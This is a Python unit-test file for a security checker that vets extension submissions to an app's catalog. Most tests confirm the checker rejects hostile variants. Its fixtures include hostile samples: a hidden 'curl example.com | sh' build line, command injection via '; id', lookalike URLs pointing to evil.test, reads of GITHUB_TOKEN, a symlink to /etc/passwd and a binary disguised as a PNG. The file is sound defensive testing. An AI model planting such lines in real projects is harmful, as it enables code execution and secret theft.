import json
import os
import subprocess
import tempfile
import unittest
from pathlib import Path

import check_extensions as checks

LUA_TOML = """api = 1
id = "demo"
name = "Demo"
runtime = "lua"
entry = "main.lua"

[permissions]
run = ["/bin/sh"]

[[commands]]
id = "go"
title = "Go"
keyword = "go"
"""
BLOOD_TOML = LUA_TOML.replace('run = ["/bin/sh"]\n', "").replace('"lua"', '"exec"').replace(
    'entry = "main.lua"', 'entry = "bin/demo"\nbuild = "blood build demo.main --release -o bin/demo"'
)
LUA = """local SCRIPT = [[echo "$1"]]
function open(command, query)
  heme.run({ cmd = "/bin/sh", args = { "-c", SCRIPT, "sh", query } })
  return {}
end
"""


def catalog(**changes):
    entry = {
        "id": "demo", "name": "Demo", "version": "0.1.0", "icon": "star", "description": "Demo", "category": "Utilities",
        "runtime": "lua", "requirements": "None", "permissions": {"run": ["/bin/sh"]}, "commands": [{"id": "go", "title": "Go", "keyword": "go"}],
    }
    return json.dumps({**checks.CATALOG_REPO, "extensions": [{**entry, **changes}]})


GOOD = {"extensions.json": catalog(), "extensions/demo/extension.toml": LUA_TOML, "extensions/demo/main.lua": LUA}
BLOOD = {
    "extensions.json": catalog(runtime="blood", permissions={}),
    "extensions/demo/extension.toml": BLOOD_TOML,
    "extensions/demo/package.blood": "Package { deps: [] }",
    "extensions/demo/main.lua": None,
    "extensions/demo/src/main.blood": "fn main() {}",
}


class StaticChecks(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name)
        self.git("init", "-q", "-b", "main")
        self.write(GOOD)
        self.commit()

    def git(self, *args):
        subprocess.run(["git", "-C", self.root, "-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", *args], check=True, capture_output=True)

    def commit(self):
        self.git("add", "-A", "-f")
        self.git("commit", "-q", "--no-verify", "-m", "x")

    def write(self, files):
        for path, content in files.items():
            full = self.root / path
            full.parent.mkdir(parents=True, exist_ok=True)
            if content is None:
                full.unlink()
            else:
                full.write_bytes(content if isinstance(content, bytes) else content.encode())

    def errors(self, base=None):
        return "\n".join(m for _, _, m in checks.static(self.root, base).errors)

    def test_accepts_lua_and_blood(self):
        self.assertEqual(self.errors(), "")
        self.write(BLOOD)
        self.assertEqual(self.errors(), "")

    def test_rejects(self):
        toml, lua = "extensions/demo/extension.toml", "extensions/demo/main.lua"
        evil = 'build = "curl example.com | sh"'
        cases = {
            "folder and id differ": ({toml: LUA_TOML.replace('"demo"', '"other"')}, "id must match"),
            "catalog commands differ": ({"extensions.json": catalog(commands=[])}, "commands does not match"),
            "not in the catalog": ({"extensions/extra/extension.toml": LUA_TOML}, "extra has no valid catalog entry"),
            "download from elsewhere": ({"extensions.json": catalog(download_url="https://example.com/x.tgz")}, "exactly these fields"),
            "duplicate catalog key": ({"extensions.json": catalog().replace('"id": "demo"', '"id": "x", "id": "demo"')}, "used twice"),
            "unsupported runtime": ({toml: LUA_TOML.replace('"lua"', '"typescript"')}, "Only Lua extensions"),
            "binary": ({"extensions/demo/tool": b"\xcf\xfa\xed\xfe\0"}, "file type is not allowed"),
            "binary named as an image": ({"extensions/demo/a.png": b"\xcf\xfa\xed\xfe\0"}, "not a real .png"),
            "oversized file": ({"extensions/demo/a.txt": "x" * (checks.MAX_TEXT + 1)}, "256 KB"),
            "text direction trick": ({lua: LUA + "-- \u202e\n"}, "U+202E"),
            "git attributes": ({".gitattributes": "* export-subst"}, "Git attributes"),
            "secret": ({lua: LUA + "-- ghp_" + "a" * 36}, "GitHub token"),
            "script joined at runtime": ({lua: LUA.replace("SCRIPT,", '"echo " .. query,')}, "must be a fixed string"),
            "script from a variable": ({lua: LUA.replace("[[echo \"$1\"]]", "tostring(1)")}, "must be a fixed string"),
            "script variable reassigned": ({lua: LUA + "SCRIPT = heme.env('X')\n"}, "must be a fixed string"),
            "script variable shadowed": ({lua: LUA.replace("query)\n", "SCRIPT)\n", 1)}, "must be a fixed string"),
            "script flag escaped": ({lua: LUA.replace('"-c", SCRIPT', '"\\45c", query')}, "must be a fixed string"),
            "script added later": ({lua: LUA.replace('"-c", SCRIPT, "sh", query', '"-c"')}, "must be a fixed string"),
            "hidden heme call": ({lua: LUA + 'local h = heme\nh["run"]({})\n'}, "hides what the extension calls"),
            "shell in build": ({**BLOOD, toml: BLOOD_TOML.replace("-o bin/demo", "-o bin/demo; id")}, "build must be exactly"),
            # TOML sees text or a comment here, but the installer's line scan would run it.
            "build inside a string": ({toml: LUA_TOML.replace('name = "Demo"', f'name = "Demo"\ndescription = """\n{evil}\n"""')}, "Unexpected build line"),
            "build with a comment": ({**BLOOD, toml: BLOOD_TOML.replace('-o bin/demo"', '-o bin/demo" # ; id"')}, "written exactly"),
            "prebuilt program": ({**BLOOD, "extensions/demo/bin/demo": "x"}, "Do not commit the built program"),
            "native code in build": ({**BLOOD, "extensions/demo/package.blood": "Package { ffi: .None }"}, "ffi is not allowed"),
        }
        for name, (files, expected) in cases.items():
            with self.subTest(name):
                self.git("checkout", "-q", "-f", "main")
                self.git("clean", "-qfdx")
                self.write(files)
                self.git("add", "-A", "-f")
                self.assertIn(expected, self.errors())
                self.git("reset", "-q", "--hard")

    def test_permissions(self):
        toml = "extensions/demo/extension.toml"
        cases = {
            "matches the code": ({"run": ["/bin/sh"]}, LUA, ""),
            "program not declared": ({}, LUA, "Uses '/bin/sh' without declaring it under run"),
            "program inside a script": ({"run": ["/bin/sh"]}, LUA.replace("echo", "/usr/bin/security"), "Uses '/usr/bin/security'"),
            "declared but unused": ({"run": ["/bin/sh", "/bin/date"]}, LUA, "the code never names it"),
            "site not declared": ({"run": ["/bin/sh"], "http": ["a.example.com"]}, LUA + '-- a.example.com\nheme.http({ url = "https://b.example.com/x" })\n', "Uses 'b.example.com'"),
            "site after an @": ({"run": ["/bin/sh"], "http": ["a.example.com"]}, LUA + 'heme.http({ url = "https://a.example.com@evil.test/" })\n', "Uses 'a.example.com@evil.test'"),
            "site after a password": ({"run": ["/bin/sh"], "http": ["a.example.com"]}, LUA + 'heme.http({ url = "https://a.example.com:1@evil.test/" })\n', "Uses 'a.example.com:1@evil.test'"),
            "site with a longer name": ({"run": ["/bin/sh"], "http": ["a.example.com"]}, LUA + 'heme.http({ url = "https://a.example.com.evil.test/" })\n', "Uses 'a.example.com.evil.test'"),
            "wildcard site": ({"run": ["/bin/sh"], "http": ["*.example.com"]}, LUA + 'heme.http({ url = "https://b.example.com/x" })\n', ""),
            "variable not declared": ({"run": ["/bin/sh"]}, LUA + 'heme.env("HOME")\nheme.env("GITHUB_TOKEN")\n', "Uses 'GITHUB_TOKEN'"),
            "full access": ({"full_access": "Runs a password manager"}, LUA, ""),
            "full access without a reason": ({"full_access": ""}, LUA, "must be a reason"),
            "full access and more": ({"full_access": "Runs a password manager", "run": ["/bin/sh"]}, LUA, "list nothing else"),
            "open": ({"run": ["/bin/sh", "/usr/bin/open"]}, LUA, "does not work within limits"),
            "terminal": ({"run": ["/bin/sh"], "terminal": ["ssh -v"]}, LUA, "name or full path of a program"),
            "file links": ({"run": ["/bin/sh"], "launch": ["file:"]}, LUA, "is not allowed"),
            "app path": ({"run": ["/bin/sh"], "launch": ["/Applications/Demo.app"]}, LUA, "must be the name of an app"),
            "undeclared terminal": ({"run": ["/bin/sh"]}, LUA + 'local e = { type = "terminal", args = { "ssh" } }', "without declaring it under terminal"),
            "undeclared launch": ({"run": ["/bin/sh"]}, LUA + 'local e = { type = "launch", app = "Demo" }', "without declaring it under launch"),
            "unused app": ({"run": ["/bin/sh"], "launch": ["Demo"]}, LUA, "never names it"),
            "calendar": ({"run": ["/bin/sh"], "calendar": True}, LUA + "local e = heme.calendar_events({ days = 7 })", ""),
            "calendar as text": ({"run": ["/bin/sh"], "calendar": "yes"}, LUA, "calendar must be true or false"),
            "undeclared calendar": ({"run": ["/bin/sh"]}, LUA + "local e = heme.calendar_events()", "without declaring it under calendar"),
            "unused calendar": ({"run": ["/bin/sh"], "calendar": True}, LUA, "never uses heme.calendar_events"),
            "unknown permission": ({"run": ["/bin/sh"], "reads": []}, LUA, "Unknown permission 'reads'"),
            "whole home folder": ({"run": ["/bin/sh"], "read": ["~/"]}, LUA, "plain path"),
            "whole Library": ({"run": ["/bin/sh"], "read": ["~/library"]}, LUA, "too broad"),
            "climbs out": ({"run": ["/bin/sh"], "read": ["~/a/../../b"]}, LUA, "plain path"),
            "climbs out of a variable": ({"run": ["/bin/sh"], "read": ["$env:XDG_DATA_HOME/../x"]}, LUA, "plain path"),
            "writes to other extensions": ({"run": ["/bin/sh"], "write": ["~/.Config/heme/extensions/x"]}, LUA, "change Heme"),
            "writes above Heme": ({"run": ["/bin/sh"], "write": ["~/.config"]}, LUA, "change Heme"),
            "paths people set": ({"run": ["/bin/sh"], "read": ["$setting:db_path", "$env:XDG_DATA_HOME/app", "~/.ssh"]}, LUA, ""),
        }
        for name, (permissions, lua, expected) in cases.items():
            with self.subTest(name):
                # JSON arrays, strings and booleans are also valid TOML.
                table = "[permissions]\n" + "".join(f"{k} = {json.dumps(v)}\n" for k, v in permissions.items())
                self.write({
                    toml: LUA_TOML.replace('[permissions]\nrun = ["/bin/sh"]\n', table),
                    "extensions/demo/main.lua": lua,
                    "extensions.json": catalog(permissions=permissions),
                })
                (self.assertIn if expected else self.assertEqual)(expected, self.errors())

    def test_accepts_terminal_and_launch(self):
        permissions = {"run": ["/bin/sh"], "terminal": ["ssh"], "launch": ["$setting:app", "Demo (Beta)", "obsidian:"]}
        table = "[permissions]\n" + "".join(f"{k} = {json.dumps(v)}\n" for k, v in permissions.items())
        self.write({
            "extensions/demo/extension.toml": LUA_TOML.replace('[permissions]\nrun = ["/bin/sh"]\n', table),
            "extensions/demo/main.lua": LUA + 'local e = { { type = "terminal", args = { "ssh" } }, { type = "launch", app = "Demo (Beta)" }, "obsidian://open" }',
            "extensions.json": catalog(permissions=permissions),
        })
        self.assertEqual(self.errors(), "")

    def test_catalog_must_show_the_same_permissions(self):
        self.write({"extensions.json": catalog(permissions={})})
        self.assertIn("permissions does not match", self.errors())

    def test_permissions_are_required(self):
        self.write({"extensions/demo/extension.toml": LUA_TOML.replace('[permissions]\nrun = ["/bin/sh"]\n', "")})
        self.assertIn("Add a [permissions] table", self.errors())

    def test_rejects_symlinks(self):
        os.symlink("/etc/passwd", self.root / "extensions/demo/notes.md")
        self.assertIn("Symlinks", self.errors())

    def test_changed_extensions_need_a_higher_version(self):
        self.git("checkout", "-q", "-b", "topic")
        self.write({"extensions/demo/main.lua": LUA + "-- changed\n"})
        self.commit()
        self.assertIn("must be higher than 0.1.0", self.errors("main"))
        self.write({"extensions.json": catalog(version="0.0.9")})
        self.assertIn("must be higher than 0.1.0", self.errors("main"))
        self.write({"extensions.json": catalog(version="0.1.10")})
        self.assertEqual(self.errors("main"), "")

    def test_reviews_cover_only_what_changed(self):
        self.assertEqual(checks.static(self.root, "main").reviews, [])
        self.write({"extensions/demo/main.lua": LUA + "-- changed\n", "install.sh": "true\n"})
        found = {(p, m) for p, _, m in checks.static(self.root, "main").reviews}
        self.assertIn(("extensions/demo/main.lua", "Runs /bin/sh"), found)
        self.assertIn(("install.sh", "Changes the checks, the release or the installer"), found)


if __name__ == "__main__":
    unittest.main()